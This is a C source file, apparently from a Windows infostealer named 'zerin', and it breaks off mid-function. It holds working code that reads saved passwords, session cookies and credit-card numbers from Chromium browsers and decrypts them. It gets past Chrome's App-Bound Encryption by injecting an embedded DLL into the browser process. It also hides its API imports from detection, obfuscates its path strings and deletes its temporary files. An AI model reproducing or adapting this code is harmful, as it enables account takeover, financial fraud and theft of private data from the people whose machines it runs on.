#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <shlobj.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <psapi.h>

/* ── Runtime-loaded crypt32.dll (keep out of IAT) ─────────────────── */

typedef BOOL (WINAPI *PFN_CryptUnprotectData)(DATA_BLOB*,LPWSTR*,DATA_BLOB*,PVOID,CRYPTPROTECT_PROMPTSTRUCT*,DWORD,DATA_BLOB*);
static HMODULE g_crypt32;
static PFN_CryptUnprotectData pfn_CryptUnprotectData;

static int load_crypt32(void) {
    if (g_crypt32) return 0;
    g_crypt32 = LoadLibraryA("crypt32.dll");
    if (!g_crypt32) return -1;
    pfn_CryptUnprotectData = (PFN_CryptUnprotectData)GetProcAddress(g_crypt32, "CryptUnprotectData");
    return pfn_CryptUnprotectData ? 0 : -1;
}

/* Embedded SQLite — single-file amalgamation */
#include "sqlite3.h"

/* ── Chromium credential grabber ───────────────────────────────────────
   Supports Chrome, Edge, Brave, Opera.
   1. Reads master encryption key from "Local State" (DPAPI-protected)
   2. Copies locked DB files to %TEMP% to avoid lock conflicts
   3. Decrypts v80+ passwords using AES-256-GCM via Windows CNG (BCrypt) */

/* ── Browser profiles ──────────────────────────────────────────────── */

typedef struct {
    const char *name;
    const char *local_state_env;  /* LOCALAPPDATA or APPDATA */
    const char *profile_subpath;
} browser_profile_t;

static char _bp_chrome[64], _bp_edge[64], _bp_brave[64], _bp_opera[64], _bp_vivaldi[64];
static browser_profile_t browsers[6];
static int _bp_init = 0;

static void init_browser_profiles(void) {
    if (_bp_init) return;
    obf_decrypt_to(OBF_CHROME_USERDATA, _bp_chrome, sizeof(_bp_chrome));
    obf_decrypt_to(OBF_EDGE_USERDATA, _bp_edge, sizeof(_bp_edge));
    obf_decrypt_to(OBF_BRAVE_USERDATA, _bp_brave, sizeof(_bp_brave));
    obf_decrypt_to(OBF_OPERA_USERDATA, _bp_opera, sizeof(_bp_opera));
    obf_decrypt_to(OBF_VIVALDI_USERDATA, _bp_vivaldi, sizeof(_bp_vivaldi));
    browsers[0] = (browser_profile_t){ "Chrome",  "LOCALAPPDATA", _bp_chrome };
    browsers[1] = (browser_profile_t){ "Edge",    "LOCALAPPDATA", _bp_edge };
    browsers[2] = (browser_profile_t){ "Brave",   "LOCALAPPDATA", _bp_brave };
    browsers[3] = (browser_profile_t){ "Opera",   "APPDATA",      _bp_opera };
    browsers[4] = (browser_profile_t){ "Vivaldi", "LOCALAPPDATA", _bp_vivaldi };
    browsers[5] = (browser_profile_t){ NULL, NULL, NULL };
    _bp_init = 1;
}

/* ── Base64 decode (minimal, for Local State key extraction) ──────── */

static const unsigned char b64_table[256] = {
    ['A']=0,['B']=1,['C']=2,['D']=3,['E']=4,['F']=5,['G']=6,['H']=7,
    ['I']=8,['J']=9,['K']=10,['L']=11,['M']=12,['N']=13,['O']=14,['P']=15,
    ['Q']=16,['R']=17,['S']=18,['T']=19,['U']=20,['V']=21,['W']=22,['X']=23,
    ['Y']=24,['Z']=25,
    ['a']=26,['b']=27,['c']=28,['d']=29,['e']=30,['f']=31,['g']=32,['h']=33,
    ['i']=34,['j']=35,['k']=36,['l']=37,['m']=38,['n']=39,['o']=40,['p']=41,
    ['q']=42,['r']=43,['s']=44,['t']=45,['u']=46,['v']=47,['w']=48,['x']=49,
    ['y']=50,['z']=51,
    ['0']=52,['1']=53,['2']=54,['3']=55,['4']=56,['5']=57,['6']=58,['7']=59,
    ['8']=60,['9']=61,['+']=62,['/']=63,
};

static int base64_decode_local(const char *in, size_t in_len, uint8_t *out, size_t *out_len) {
    size_t olen = 0;
    uint32_t accum = 0;
    int bits = 0;
    for (size_t i = 0; i < in_len; i++) {
        char c = in[i];
        if (c == '=' || c == '\n' || c == '\r' || c == ' ') continue;
        accum = (accum << 6) | b64_table[(unsigned char)c];
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out[olen++] = (uint8_t)(accum >> bits);
        }
    }
    *out_len = olen;
    return 0;
}

/* ── Extract encrypted_key from Local State JSON ──────────────────── */

static int extract_master_key(const char *local_state_path, uint8_t *key_out) {
    /* Read file */
    HANDLE hf = CreateFileA(local_state_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return -1;

    DWORD fsize = GetFileSize(hf, NULL);
    if (fsize == 0 || fsize > 2 * 1024 * 1024) {
        CloseHandle(hf);
        return -1;
    }

    char *data = (char *)malloc(fsize + 1);
    if (!data) { CloseHandle(hf); return -1; }

    DWORD bytesRead;
    ReadFile(hf, data, fsize, &bytesRead, NULL);
    CloseHandle(hf);
    data[bytesRead] = '\0';

    /* Find "encrypted_key":"<base64>" — handle optional space after colon.
       Also skip "app_bound_encrypted_key" by requiring quote before "encrypted" */
    const char *needle = "\"encrypted_key\":\"";
    char *start = strstr(data, needle);
    if (!start) {
        /* Try with space after colon */
        needle = "\"encrypted_key\": \"";
        start = strstr(data, needle);
    }
    if (!start) { free(data); return -1; }
    start += strlen(needle);

    char *end = strchr(start, '"');
    if (!end) { free(data); return -1; }

    size_t b64_len = end - start;
    uint8_t *decoded = (uint8_t *)malloc(b64_len);
    if (!decoded) { free(data); return -1; }

    size_t decoded_len = 0;
    base64_decode_local(start, b64_len, decoded, &decoded_len);
    free(data);

    /* decoded starts with "DPAPI" (5 bytes), then the DPAPI blob */
    if (decoded_len < 6 || memcmp(decoded, "DPAPI", 5) != 0) {
        free(decoded);
        return -1;
    }

    /* DPAPI decrypt */
    if (load_crypt32() != 0) { free(decoded); return -1; }
    DATA_BLOB in_blob, out_blob;
    in_blob.pbData = decoded + 5;
    in_blob.cbData = (DWORD)(decoded_len - 5);

    if (!pfn_CryptUnprotectData(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob)) {
        free(decoded);
        return -1;
    }

    if (out_blob.cbData != 32) {
        LocalFree(out_blob.pbData);
        free(decoded);
        return -1;
    }

    memcpy(key_out, out_blob.pbData, 32);
    LocalFree(out_blob.pbData);
    free(decoded);
    return 0;
}

/* ── App-Bound Key extraction via DLL injection (Chrome 127+) ─────
   Chrome 127+ uses App-Bound Encryption for passwords/cookies.
   The key is decrypted by Chrome's IElevator COM service, which
   validates that the CALLER is a signed Chrome binary.
   We inject a tiny helper DLL into a Chrome process so the COM call
   originates from a trusted context.

   Flow:
     1. Base64-decode "app_bound_encrypted_key" from Local State
     2. Strip 4-byte "APPB" header
     3. Write raw blob to %TEMP%\ze_in.bin
     4. Write embedded elevator.dll to %TEMP%
     5. Start Chrome headless, inject DLL via LoadLibraryA
     6. DLL calls COM DecryptData, writes result to %TEMP%\ze_out.bin
     7. Read back the 32-byte AES-256 master key
     8. Terminate Chrome, clean up temp files
*/

#include "elevator_blob.h"

/* Browser type indices (must match elevator.c) */
#define ELEV_CHROME 0
#define ELEV_BRAVE  1
#define ELEV_EDGE   2

/* ── Find browser executable path ─────────────────────────────────── */

static int find_browser_exe(const char *browser_name, char *exe_path, size_t cap) {
    const char *prog = getenv("ProgramFiles");
    const char *prog86 = getenv("ProgramFiles(x86)");
    const char *local = getenv("LOCALAPPDATA");

    struct { const char *name; const char *sub; } map[] = {
        {"Chrome", "\\Google\\Chrome\\Application\\chrome.exe"},
        {"Brave",  "\\BraveSoftware\\Brave-Browser\\Application\\brave.exe"},
        {"Edge",   "\\Microsoft\\Edge\\Application\\msedge.exe"},
    };

    const char *sub = NULL;
    for (int i = 0; i < 3; i++) {
        if (strcmp(browser_name, map[i].name) == 0) { sub = map[i].sub; break; }
    }
    if (!sub) return -1;

    const char *bases[] = { prog, prog86, local };
    for (int i = 0; i < 3; i++) {
        if (!bases[i]) continue;
        snprintf(exe_path, cap, "%s%s", bases[i], sub);
        if (GetFileAttributesA(exe_path) != INVALID_FILE_ATTRIBUTES) return 0;
    }
    return -1;
}

/* ── Find a running browser process by exe name ───────────────────── */

static DWORD find_running_browser(const char *exe_name) {
    DWORD pids[1024];
    DWORD cbNeeded;
    if (!EnumProcesses(pids, sizeof(pids), &cbNeeded)) return 0;
    DWORD count = cbNeeded / sizeof(DWORD);

    for (DWORD i = 0; i < count; i++) {
        if (pids[i] == 0) continue;
        HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                FALSE, pids[i]);
        if (!hp) continue;

        char name[MAX_PATH] = "";
        HMODULE hMod;
        DWORD cbMod;
        if (EnumProcessModules(hp, &hMod, sizeof(hMod), &cbMod)) {
            GetModuleBaseNameA(hp, hMod, name, sizeof(name));
        }
        if (_stricmp(name, exe_name) == 0) {
            CloseHandle(hp);
            return pids[i];
        }
        CloseHandle(hp);
    }
    return 0;
}

/* ── Inject elevator DLL into browser and get decrypted key ────────── */

static int inject_and_decrypt_abk(const char *browser_name, int browser_type,
                                   const uint8_t *enc_key, DWORD enc_key_len,
                                   uint8_t *key_out, json_buf_t *errors) {
    char tmp[MAX_PATH];
    GetTempPathA(MAX_PATH, tmp);

    DWORD tick = GetTickCount();
    char in_path[MAX_PATH], out_path[MAX_PATH], dll_path[MAX_PATH];
    snprintf(in_path, MAX_PATH, "%sze_in.bin", tmp);
    snprintf(out_path, MAX_PATH, "%sze_out.bin", tmp);
    snprintf(dll_path, MAX_PATH, "%sze_%lu.dll", tmp, tick);

    int result = -1;
    HANDLE hEvent = NULL;
    HANDLE hProcess = NULL;
    int launched_process = 0;  /* 1 if we launched a new process (need to kill it) */

    /* 1. Write input file: [1B browser_type][4B data_len LE][data...] */
    {
        HANDLE hIn = CreateFileA(in_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        if (hIn == INVALID_HANDLE_VALUE) {
            jb_add_error(errors, browser_name, "abk: step1 write failed");
            goto cleanup;
        }
        DWORD nw;
        BYTE btype = (BYTE)browser_type;
        WriteFile(hIn, &btype, 1, &nw, NULL);
        WriteFile(hIn, &enc_key_len, 4, &nw, NULL);
        WriteFile(hIn, enc_key, enc_key_len, &nw, NULL);
        CloseHandle(hIn);
    }

    /* 2. Write elevator DLL from embedded byte array */
    {
        HANDLE hDll = CreateFileA(dll_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        if (hDll == INVALID_HANDLE_VALUE) {
            jb_add_error(errors, browser_name, "abk: step2 write failed");
            goto cleanup;
        }
        DWORD nw;
        WriteFile(hDll, ELEVATOR_DLL, ELEVATOR_DLL_SIZE, &nw, NULL);
        CloseHandle(hDll);
    }

    /* 3. Create named event for completion signaling */
    hEvent = CreateEventA(NULL, TRUE, FALSE, "Global\\ZeElevDone");
    if (!hEvent) {
        jb_add_error(errors, browser_name, "abk: step3 event failed");
        goto cleanup;
    }

    /* 4. Try to find an ALREADY RUNNING browser process first (more reliable).
       If none running, launch headless. */
    {
        /* Map browser name to exe name for process search */
        const char *exe_names[] = { NULL, NULL, NULL };
        if (strcmp(browser_name, "Chrome") == 0) { exe_names[0] = "chrome.exe"; }
        else if (strcmp(browser_name, "Brave") == 0) { exe_names[0] = "brave.exe"; }
        else if (strcmp(browser_name, "Edge") == 0) { exe_names[0] = "msedge.exe"; }

        DWORD pid = 0;
        if (exe_names[0]) {
            pid = find_running_browser(exe_names[0]);
        }

        if (pid != 0) {
            /* Found running browser — open it for injection */
            hProcess = OpenProcess(PROCESS_VM_WRITE | PROCESS_VM_OPERATION |
                                   PROCESS_CREATE_THREAD | PROCESS_VM_READ, FALSE, pid);
            if (!hProcess) {
                char err[128];
                snprintf(err, sizeof(err), "abk: open running browser failed err=%lu", GetLastError());
                jb_add_error(errors, browser_name, err);
                /* Fall through to launch headless */
            }
        }

        if (!hProcess) {
            /* No running browser or can't open — launch headless */
            char exe_path[MAX_PATH];
            if (find_browser_exe(browser_name, exe_path, sizeof(exe_path)) != 0) {
                jb_add_error(errors, browser_name, "abk: browser exe not found");
                goto cleanup;
            }

            char cmd_line[MAX_PATH * 2];
            snprintf(cmd_line, sizeof(cmd_line),
                     "\"%s\" --headless=new --disable-gpu --no-first-run --no-default-browser-check",
                     exe_path);

            STARTUPINFOA si = {0};
            si.cb = sizeof(si);
            si.dwFlags = STARTF_USESHOWWINDOW;
            si.wShowWindow = SW_HIDE;
            PROCESS_INFORMATION pi = {0};

            if (!CreateProcessA(NULL, cmd_line, NULL, NULL, FALSE,
                                CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
                jb_add_error(errors, browser_name, "abk: step4 launch failed");
                goto cleanup;
            }
            hProcess = pi.hProcess;
            CloseHandle(pi.hThread);
            launched_process = 1;

            /* Wait for fresh process to initialize */
            Sleep(2000);
        }
    }

    /* 5. Inject DLL via VirtualAllocEx + WriteProcessMemory + CreateRemoteThread(LoadLibraryA) */
    {
        HMODULE hK32 = GetModuleHandleA("kernel32.dll");
        FARPROC pLoadLib = GetProcAddress(hK32, "LoadLibraryA");

        /* Resolve injection APIs at runtime (keep out of IAT) */
        typedef LPVOID (WINAPI *PFN_VAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
        typedef BOOL   (WINAPI *PFN_WPM)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *);
        typedef HANDLE (WINAPI *PFN_CRT)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T,
                                         LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);

        PFN_VAE pVAE = (PFN_VAE)GetProcAddress(hK32, "VirtualAllocEx");
        PFN_WPM pWPM = (PFN_WPM)GetProcAddress(hK32, "WriteProcessMemory");
        PFN_CRT pCRT = (PFN_CRT)GetProcAddress(hK32, "CreateRemoteThread");

        if (!pVAE || !pWPM || !pCRT || !pLoadLib) {
            jb_add_error(errors, browser_name, "abk: step5 resolve failed");
            goto cleanup;
        }

        size_t path_len = strlen(dll_path) + 1;
        LPVOID remote_str = pVAE(hProcess, NULL, path_len,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!remote_str) {
            jb_add_error(errors, browser_name, "abk: step5 alloc failed");
            goto cleanup;
        }

        if (!pWPM(hProcess, remote_str, dll_path, path_len, NULL)) {
            jb_add_error(errors, browser_name, "abk: step5 write failed");
            goto cleanup;
        }

        HANDLE hThread = pCRT(hProcess, NULL, 0,
                               (LPTHREAD_START_ROUTINE)pLoadLib, remote_str, 0, NULL);
        if (!hThread) {
            jb_add_error(errors, browser_name, "abk: step5 thread failed");
            goto cleanup;
        }

        /* Wait for DLL to signal completion (timeout 5s) */
        WaitForSingleObject(hEvent, 5000);
        CloseHandle(hThread);
    }

    /* 7. Read output file: [4B status][4B out_len][data...] */
    Sleep(200);
    {
        HANDLE hOut = CreateFileA(out_path, GENERIC_READ, FILE_SHARE_READ,
                                  NULL, OPEN_EXISTING, 0, NULL);
        if (hOut == INVALID_HANDLE_VALUE) {
            jb_add_error(errors, browser_name, "abk: step6 no output");
            goto cleanup;
        }

        BYTE out_hdr[8];
        DWORD nr;
        if (!ReadFile(hOut, out_hdr, 8, &nr, NULL) || nr < 8) {
            CloseHandle(hOut);
            jb_add_error(errors, browser_name, "abk: step6 output truncated");
            goto cleanup;
        }

        DWORD status = *(DWORD *)out_hdr;
        DWORD out_len = *(DWORD *)(out_hdr + 4);

        if (status != 0) {
            char err[128];
            snprintf(err, sizeof(err), "abk: step6 decrypt failed (0x%08lX)", status);
            jb_add_error(errors, browser_name, err);
            CloseHandle(hOut);
            goto cleanup;
        }

        if (out_len == 32) {
            /* COM returns raw 32-byte AES-256 key directly */
            BYTE key_data[32];
            ReadFile(hOut, key_data, 32, &nr, NULL);
            if (nr == 32) {
                memcpy(key_out, key_data, 32);
                result = 0;
            } else {
                jb_add_error(errors, browser_name, "abk: step6 short read");
            }
        } else if (out_len > 0 && out_len <= 4096) {
            /* Unexpected length — read and try to extract key */
            BYTE *out_data = (BYTE *)malloc(out_len);
            if (out_data) {
                ReadFile(hOut, out_data, out_len, &nr, NULL);
                if (out_len >= 32) {
                    memcpy(key_out, out_data + out_len - 32, 32);
                    result = 0;
                } else {
                    char err[128];
                    snprintf(err, sizeof(err), "abk: step6 output too small (%lu)", out_len);
                    jb_add_error(errors, browser_name, err);
                }
                free(out_data);
            }
        } else {
            char err[128];
            snprintf(err, sizeof(err), "abk: step6 bad length %lu", out_len);
            jb_add_error(errors, browser_name, err);
        }
        CloseHandle(hOut);
    }

cleanup:
    if (hProcess) {
        if (launched_process) TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
    }
    if (hEvent) CloseHandle(hEvent);

    /* Delete temp files */
    DeleteFileA(in_path);
    DeleteFileA(out_path);
    DeleteFileA(dll_path);

    return result;
}

/* ── Extract app-bound key from Local State via DLL injection ─────── */

static int extract_app_bound_key(const char *local_state_path, const char *browser_name,
                                  uint8_t *key_out, json_buf_t *errors) {
    /* Read Local State */
    HANDLE hf = CreateFileA(local_state_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        jb_add_error(errors, browser_name, "abk: cannot open Local State");
        return -1;
    }

    DWORD fsize = GetFileSize(hf, NULL);
    if (fsize == 0 || fsize > 2 * 1024 * 1024) {
        CloseHandle(hf);
        jb_add_error(errors, browser_name, "abk: Local State too large or empty");
        return -1;
    }

    char *data = (char *)malloc(fsize + 1);
    if (!data) { CloseHandle(hf); return -1; }

    DWORD bytesRead;
    ReadFile(hf, data, fsize, &bytesRead, NULL);
    CloseHandle(hf);
    data[bytesRead] = '\0';

    /* Find "app_bound_encrypted_key":"<base64>" */
    const char *needle = "\"app_bound_encrypted_key\":\"";
    char *start = strstr(data, needle);
    if (!start) {
        needle = "\"app_bound_encrypted_key\": \"";
        start = strstr(data, needle);
    }
    if (!start) {
        free(data);
        jb_add_error(errors, browser_name, "abk: app_bound_encrypted_key not found in Local State");
        return -1;
    }
    start += strlen(needle);

    char *end = strchr(start, '"');
    if (!end) {
        free(data);
        jb_add_error(errors, browser_name, "abk: malformed app_bound_encrypted_key value");
        return -1;
    }

    size_t b64_len = end - start;
    uint8_t *decoded = (uint8_t *)malloc(b64_len);
    if (!decoded) { free(data); return -1; }

    size_t decoded_len = 0;
    base64_decode_local(start, b64_len, decoded, &decoded_len);
    free(data);

    /* After base64 decode: "APPB" (4 bytes) + encrypted blob.
       Pass the blob (minus header) DIRECTLY to COM — no local DPAPI.
       Chrome's elevation_service.exe does DPAPI internally at SYSTEM level. */
    if (decoded_len < 5) {
        char err[128];
        snprintf(err, sizeof(err), "abk: decoded key too short (%zu bytes)", decoded_len);
        jb_add_error(errors, browser_name, err);
        free(decoded);
        return -1;
    }
    if (memcmp(decoded, "APPB", 4) != 0) {
        char err[128];
        snprintf(err, sizeof(err), "abk: wrong header (got 0x%02X%02X%02X%02X, expected APPB)",
                 decoded[0], decoded[1], decoded[2], decoded[3]);
        jb_add_error(errors, browser_name, err);
        free(decoded);
        return -1;
    }

    (void)errors; /* key-found is not an error, don't log */

    /* Determine browser type index */
    int browser_type = ELEV_CHROME;
    if (strcmp(browser_name, "Brave") == 0) browser_type = ELEV_BRAVE;
    else if (strcmp(browser_name, "Edge") == 0) browser_type = ELEV_EDGE;

    /* Inject DLL into browser, call COM DecryptData, get key */
    int ret = inject_and_decrypt_abk(browser_name, browser_type,
                                      decoded + 4, (DWORD)(decoded_len - 4),
                                      key_out, errors);

    /* Success is not an error — don't log it */

    free(decoded);
    return ret;
}

/* ── AES-256-GCM decrypt (Windows CNG) ────────────────────────────── */

static int aes_gcm_decrypt(const uint8_t *key, const uint8_t *nonce, size_t nonce_len,
                           const uint8_t *ciphertext, size_t ct_len,
                           const uint8_t *tag, size_t tag_len,
                           uint8_t *plaintext) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    int ret = -1;

    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (status != 0) return -1;

    status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                               (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                               sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    if (status != 0) goto cleanup;

    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
                                        (PUCHAR)key, 32, 0);
    if (status != 0) goto cleanup;

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (PUCHAR)nonce;
    authInfo.cbNonce = (ULONG)nonce_len;
    authInfo.pbTag = (PUCHAR)tag;
    authInfo.cbTag = (ULONG)tag_len;

    ULONG ptLen = 0;
    status = BCryptDecrypt(hKey, (PUCHAR)ciphertext, (ULONG)ct_len,
                           &authInfo, NULL, 0,
                           plaintext, (ULONG)ct_len, &ptLen, 0);
    if (status == 0) ret = (int)ptLen;

cleanup:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return ret;
}

/* ── Decrypt a Chromium v80+ encrypted value ──────────────────────── */

/* Two master keys: v10/v11 uses DPAPI key, v20 uses app-bound key */
static uint8_t g_ab_key[32];  /* app-bound key for v20 */
static int     g_ab_key_valid = 0;

static int decrypt_chromium_value(const uint8_t *encrypted, size_t enc_len,
                                  const uint8_t *master_key,
                                  char *out, size_t out_cap) {
    out[0] = '\0';

    if (enc_len < 3) return -1;

    /* v10/v11: standard DPAPI key */
    if (memcmp(encrypted, "v10", 3) == 0 || memcmp(encrypted, "v11", 3) == 0) {
        if (enc_len < 3 + 12 + 16 + 1) return -1;

        const uint8_t *nonce = encrypted + 3;
        const uint8_t *ct = encrypted + 3 + 12;
        size_t ct_len = enc_len - 3 - 12 - 16;
        const uint8_t *tag = encrypted + enc_len - 16;

        uint8_t *plain = (uint8_t *)malloc(ct_len + 1);
        if (!plain) return -1;

        int pt_len = aes_gcm_decrypt(master_key, nonce, 12, ct, ct_len, tag, 16, plain);
        if (pt_len < 0) {
            free(plain);
            return -1;
        }

        size_t cplen = (size_t)pt_len;
        if (cplen >= out_cap) cplen = out_cap - 1;
        memcpy(out, plain, cplen);
        out[cplen] = '\0';
        free(plain);
        return 0;
    }

    /* v20: app-bound encryption (Chrome 127+) — same AES-GCM but with app-bound key */
    if (memcmp(encrypted, "v20", 3) == 0) {
        if (!g_ab_key_valid) return -1;
        if (enc_len < 3 + 12 + 16 + 1) return -1;

        const uint8_t *nonce = encrypted + 3;
        const uint8_t *ct = encrypted + 3 + 12;
        size_t ct_len = enc_len - 3 - 12 - 16;
        const uint8_t *tag = encrypted + enc_len - 16;

        uint8_t *plain = (uint8_t *)malloc(ct_len + 1);
        if (!plain) return -1;

        int pt_len = aes_gcm_decrypt(g_ab_key, nonce, 12, ct, ct_len, tag, 16, plain);
        if (pt_len < 0) {
            free(plain);
            return -1;
        }

        size_t cplen = (size_t)pt_len;
        if (cplen >= out_cap) cplen = out_cap - 1;
        memcpy(out, plain, cplen);
        out[cplen] = '\0';
        free(plain);
        return 0;
    }

    /* Legacy DPAPI (no version prefix) */
    if (load_crypt32() != 0) return -1;
    DATA_BLOB in_blob, out_blob;
    in_blob.pbData = (BYTE *)encrypted;
    in_blob.cbData = (DWORD)enc_len;
    if (pfn_CryptUnprotectData(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob)) {
        size_t cplen = out_blob.cbData;
        if (cplen >= out_cap) cplen = out_cap - 1;
        memcpy(out, out_blob.pbData, cplen);
        out[cplen] = '\0';
        LocalFree(out_blob.pbData);
        return 0;
    }

    return -1;
}

/* ── Copy locked DB to temp ────────────────────────────────────────── */

static int copy_to_temp(const char *src, char *temp_path, size_t temp_cap) {
    const char *tmp = getenv("TEMP");
    if (!tmp) tmp = getenv("TMP");
    if (!tmp) return -1;

    snprintf(temp_path, temp_cap, "%s\\zerin_creds_%u.db",
             tmp, (unsigned)GetTickCount());

    return CopyFileA(src, temp_path, FALSE) ? 0 : -1;
}

/* ── Grab passwords from a Chromium Login Data DB ──────────────────── */

static void grab_chromium_passwords(json_buf_t *j, const char *browser_name,
                                     const char *db_path, const uint8_t *master_key) {
    char temp_db[MAX_PATH];
    if (copy_to_temp(db_path, temp_db, sizeof(temp_db)) < 0) return;

    sqlite3 *db = NULL;
    if (sqlite3_open_v2(temp_db, &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) {
        DeleteFileA(temp_db);
        return;
    }

    sqlite3_stmt *stmt = NULL;
    const char *sql = "SELECT origin_url, username_value, password_value FROM logins";
    if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        DeleteFileA(temp_db);
        return;
    }

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        const char *url = (const char *)sqlite3_column_text(stmt, 0);
        const char *user = (const char *)sqlite3_column_text(stmt, 1);
        const uint8_t *enc_pass = (const uint8_t *)sqlite3_column_blob(stmt, 2);
        int enc_len = sqlite3_column_bytes(stmt, 2);

        if (!url || !user || !enc_pass || enc_len <= 0) continue;

        char password[1024] = "";
        decrypt_chromium_value(enc_pass, (size_t)enc_len, master_key, password, sizeof(password));

        /* Skip entries with no useful data */
        if (!url[0] && !user[0] && !password[0]) continue;

        jb_begin_obj(j);
        jb_kv(j, "browser", browser_name);
        jb_kv(j, "url", url);
        jb_kv(j, "username", user);
        jb_kv(j, "password", password);
        jb_end_obj(j);
    }

    sqlite3_finalize(stmt);
    sqlite3_close(db);
    DeleteFileA(temp_db);
}

/* ── Grab cookies from a Chromium Cookies DB ───────────────────────── */

static void grab_chromium_cookies(json_buf_t *j, const char *browser_name,
                                   const char *db_path, const uint8_t *master_key) {
    char temp_db[MAX_PATH];
    if (copy_to_temp(db_path, temp_db, sizeof(temp_db)) < 0) return;

    sqlite3 *db = NULL;
    if (sqlite3_open_v2(temp_db, &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) {
        DeleteFileA(temp_db);
        return;
    }

    sqlite3_stmt *stmt = NULL;
    const char *sql = "SELECT host_key, name, encrypted_value FROM cookies LIMIT 500";
    if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        DeleteFileA(temp_db);
        return;
    }

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        const char *host = (const char *)sqlite3_column_text(stmt, 0);
        const char *name = (const char *)sqlite3_column_text(stmt, 1);
        const uint8_t *enc_val = (const uint8_t *)sqlite3_column_blob(stmt, 2);
        int enc_len = sqlite3_column_bytes(stmt, 2);

        if (!host || !name || !enc_val || enc_len <= 0) continue;

        char value[2048] = "";
        decrypt_chromium_value(enc_val, (size_t)enc_len, master_key, value, sizeof(value));

        jb_begin_obj(j);
        jb_kv(j, "browser", browser_name);
        jb_kv(j, "host", host);
        jb_kv(j, "name", name);
        jb_kv(j, "value", value);
        jb_end_obj(j);
    }

    sqlite3_finalize(stmt);
    sqlite3_close(db);
    DeleteFileA(temp_db);
}

/* ── Grab credit cards from a Chromium Web Data DB ─────────────────── */

static void grab_chromium_cards(json_buf_t *j, const char *browser_name,
                                 const char *db_path, const uint8_t *master_key) {
    char temp_db[MAX_PATH];
    if (copy_to_temp(db_path, temp_db, sizeof(temp_db)) < 0) return;

    sqlite3 *db = NULL;
    if (sqlite3_open_v2(temp_db, &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) {
        DeleteFileA(temp_db);
        return;
    }

    sqlite3_stmt *stmt = NULL;
    const char *sql = "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year FROM credit_cards";
    if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        DeleteFileA(temp_db);
        return;
    }

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        const char *name = (const char *)sqlite3_column_text(stmt, 0);
        const uint8_t *enc_num = (const uint8_t *)sqlite3_column_blob(stmt, 1);
        int enc_len = sqlite3_column_bytes(stmt, 1);
        int exp_month = sqlite3_column_int(stmt, 2);
        int exp_year = sqlite3_column_int(stmt, 3);

        char number[256] = "";
        if (enc_num && enc_len > 0)
            decrypt_chromium_value(enc_num, (size_t)enc_len, master_key, number, sizeof(number));

        char exp[16];
        snprintf(exp, sizeof(exp), "%02d/%d", exp_month, exp_year);

        jb_begin_obj(j);
        jb_kv(j, "browser", browser_name);
        jb_kv(j, "name", name ? name : "");
        jb_kv(j, "number", number);
        jb_kv(j, "exp", exp);
        jb_end_obj(j);
    }

    sqlite3_finalize(stmt);
    sqlite3_close(db);
    DeleteFileA(temp_db);
}

/* ── Find profile directories (Default, Profile 1, etc.) ──────────── */

static int find_profiles(const char *user_data_dir, char profiles[][MAX_PATH], int max_profiles) {
    int count = 0;

    /* Check "Default" profile */
    char default_path[MAX_PATH];
    snprintf(default_path, sizeof(default_path), "%s\\Default", user_data_dir);
    if (GetFileAttributesA(default_path) != INVALID_FILE_ATTRIBUTES) {
        strncpy(profiles[count], default_path, MAX_PATH - 1);
        count++;
    }

    /* Check "Profile N" directories */
    for (int n = 1; n <= 20 && count < max_profiles; n++) {
        char prof_path[MAX_PATH];
        snprintf(prof_path, sizeof(prof_path), "%s\\Profile %d", user_data_dir, n);
        if (GetFileAttributesA(prof_path) != INVALID_FILE_ATTRIBUTES) {
            strncpy(profiles[count], prof_path, MAX_PATH - 1);
            count++;
        }
    }

    return count;
}

/* ── Main Chromium grabber ─────────────────────────────────────────── */

void creds_grab_chromium(json_buf_t *j, json_buf_t *errors) {
    /* Initialize arrays */
    jb_begin_arr(j, "chrome_passwords");
    /* We'll close and reopen arrays per category across all browsers */
    int pw_started = 1;

